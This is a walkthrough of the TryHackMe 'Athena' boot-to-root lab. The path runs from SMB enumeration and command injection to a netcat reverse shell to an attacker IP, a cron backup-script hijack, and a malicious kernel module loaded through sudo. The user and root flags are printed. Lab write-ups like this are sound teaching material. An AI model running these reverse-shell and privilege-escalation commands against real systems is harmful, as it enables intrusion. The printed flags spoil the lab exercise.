# Athena — TryHackMe Walkthrough

**Category:** CTF / Boot2Root
**Read time:** ~6 min

## Overview
Box exposes HTTP and SMB. Path to root: SMB enumeration → command injection on a web ping utility → shell as `www-data` → cron/backup script hijack → shell as `athena` → sudo-abusable kernel module → root.

---

## 1. Reconnaissance
- Ran `rustscan` for initial port discovery.
- Identified **HTTP** and **SMB** services as the attack surface.
- Enumerated the HTTP source code and hidden directories — nothing useful found initially.

## 2. SMB Enumeration
- Enumerated SMB shares and accessed the **public** share.
- Found a **hidden directory** referenced inside the share.
- Browsing to it revealed a web page hosting a **ping utility** (takes an IP, pings it, returns output in a separate window).
- Supplying non-standard input/symbols to the ping field triggered unexpected behavior — indicator of possible command injection.

## 3. Exploiting Command Injection
- Used **Commix** (Command Injection Exploiter) to confirm and exploit the vulnerability.
- Captured the vulnerable request in **Burp Suite**, saved it as `request.txt`.
- Ran Commix against the saved request:
  ```bash
  commix -r /home/kali/tmp/request.txt
  ```
- Commix identified the `ip` POST parameter as injectable (results-based classic OS command injection).
- Accepted the pseudo-terminal shell prompt → obtained an interactive shell as `www-data`.

## 4. Initial Foothold — `www-data`
- Confirmed shell access:
  ```bash
  whoami   # www-data
  ```
- Upgraded to a full reverse shell:
  ```bash
  nc 10.17.86.42 9999 -e /bin/bash
  ```

## 5. Privilege Escalation Recon — pspy
- Uploaded and ran **pspy64** to monitor running/scheduled processes without needing elevated privileges:
  ```bash
  wget http://10.17.86.42:9090/pspy64
  ./pspy64
  ```
- Observed a recurring cron-driven script: `/usr/share/backup/backup.sh`, executed under **UID 1001** (user `athena`).

## 6. Escalating to `athena` via Backup Script Hijack
- Reviewed the script's contents:
  ```bash
  cat /usr/share/backup/backup.sh
  ```
  It backed up `/home/athena/notes/*` into a zip and cleaned up temp files.
- Since `www-data` had **write access** to the script, overwrote it with a reverse shell payload:
  ```bash
  echo "nc 10.17.86.42 9876 -e /bin/bash" > /usr/share/backup/backup.sh
  ```
- Set up a listener and waited for the cron job to trigger:
  ```bash
  nc -nvlp 9876
  ```
- Cron executed the modified script → received a shell as **`athena`**.
- Stabilized the shell:
  ```bash
  python3 -c "import pty;pty.spawn('/bin/bash')"
  ```
- **User flag:** `857c4a4fbac638afb6c7ee45eb3e1a28`

## 7. Privilege Escalation — `athena` to `root`
- Checked sudo permissions:
  ```bash
  sudo -l
  ```
  Result: `athena` could run, **NOPASSWD**:
  ```
  /usr/sbin/insmod /mnt/.../secret/venom.ko
  ```
- Navigated to the module's location and located `venom.ko`, a custom kernel module.
- Served the file locally and downloaded it to the attacker machine for analysis:
  ```bash
  python3 -m http.server 1234
  ```
- Reverse-engineered `venom.ko` with **Ghidra** to understand its behavior before loading it.
- Loaded the module as permitted by sudo:
  ```bash
  sudo /usr/sbin/insmod /mnt/.../secret/venom.ko
  ```
- Triggered the module's privilege-escalation behavior via a specific signal:
  ```bash
  kill -57 0
  ```
- Confirmed root access:
  ```bash
  whoami   # root
  ```
- **Root flag:** `aecd4a3497cd2ec4c71a2315030bd48`

---

## Attack Chain Summary
| Stage | Technique | Result |
|---|---|---|
| Recon | `rustscan` | Found HTTP + SMB |
| Enum | SMB share browsing | Discovered hidden web endpoint |
| Exploit | Command injection via Commix (ping utility) | Shell as `www-data` |
| Privesc 1 | Cron script (`backup.sh`) hijack, found via `pspy64` | Shell as `athena` |
| Privesc 2 | Sudo-permitted `insmod` of custom malicious kernel module (`venom.ko`) | Root shell |

## Tools Used
- `rustscan` — port scanning
- SMB client tools — share enumeration
- Burp Suite — request capture
- Commix — automated command injection exploitation
- Netcat (`nc`) — reverse shells
- `pspy64` — unprivileged process monitoring
- Ghidra — kernel module decompilation/analysis
